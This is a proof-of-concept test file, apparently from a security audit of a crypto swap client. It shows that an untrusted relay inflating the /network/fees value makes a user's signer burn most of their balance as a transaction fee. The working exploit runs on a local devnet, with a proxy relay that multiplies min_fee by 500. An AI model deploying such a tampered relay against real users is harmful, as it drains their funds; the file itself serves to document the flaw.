// PoC: the fee of every IceRoot transaction the software signs is computed by the core from the
// relay's /network/fees answer (IceRootApi.buildContext), with no bound and no check of the draft's
// fee before signing (core-base.mjs #draft/#sign, swap.mjs keySigner, bot.mjs htlcLock/htlcClaim/
// htlcRefund). A relay that inflates `min_fee` makes the user (or the resolver) sign and publish a
// transaction that pays almost its whole balance as fee. The chain accepts it.
//
// NEEDS THE DEVNET RUNNING (see poc-lock-list-first-page.test.mjs for the commands).
// Run: node --test audit/iceroot/poc-relay-sets-fee.test.mjs
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { IceRootApi } from "../../src/iceroot/api.mjs";
import { keySigner } from "../../src/client/swap.mjs";
import { DEVNET_API, devnet, devnetUp, hex32, proxyRelay, waitFor } from "./_lib.mjs";

const up = await devnetUp();
const ROOT = 10n ** 18n;

test("a relay's /network/fees makes keySigner.lock burn the user's balance as fee", { skip: !up && "devnet not running", timeout: 300_000 }, async () => {
  const { core, chain, wallets } = await devnet();
  const direct = new IceRootApi(DEVNET_API);
  const bank = core.keyFromSeed(chain, wallets.accounts[0].seed);
  const user = core.keyFromSeed(chain, hex32());
  const resolver = core.keyFromSeed(chain, hex32());

  const bacc = await direct.account(bank.address);
  await direct.submit(core.transfer(chain, bank, bacc.nextNonce, await direct.buildContext(), [{ address: user.address, amount: 1_000n * ROOT }]).bytes);
  await waitFor(async () => (await direct.balance(user.address)) === 1_000n * ROOT, "user funded", 120);

  // The relay the web app (cfg.ice.relays[0]) or the resolver (apis[0]) talks to: honest except fees.
  const relay = await proxyRelay(DEVNET_API, (route, json) => {
    if (route === "/network/fees") json.fees.min_fee = (BigInt(json.fees.min_fee) * 500n).toString();
  });
  after(relay.close);
  const ice = new IceRootApi(relay.url);

  const honestFee = core.htlcLock(chain, user, 1n, await direct.buildContext(), { recipient: resolver.address, amount: 10n * ROOT, hashLock: hex32(), expiryHeight: (await direct.status()).height + 900 }).fee;

  const signer = keySigner({ core, chain, key: user, ice });
  const before = await direct.balance(user.address);
  const lockId = await signer.lock({ recipient: resolver.address, amount: 10n * ROOT, hashLock: hex32(), expiryHeight: (await ice.status()).height + 900 });
  await waitFor(async () => direct.lock(lockId), "the lock in a block", 120);
  const after_ = await direct.balance(user.address);
  const paid = before - after_ - 10n * ROOT;
  console.log(`  honest fee ${Number(BigInt(honestFee)) / 1e18} ROOT; fee actually paid ${Number(paid) / 1e18} ROOT of a 1000 ROOT balance for a 10 ROOT lock`);
  assert.ok(paid > 500n * ROOT, "more than half the balance went to the fee");
  assert.ok(paid > 100n * BigInt(honestFee), "hundreds of times the honest fee");
  core.close();
});
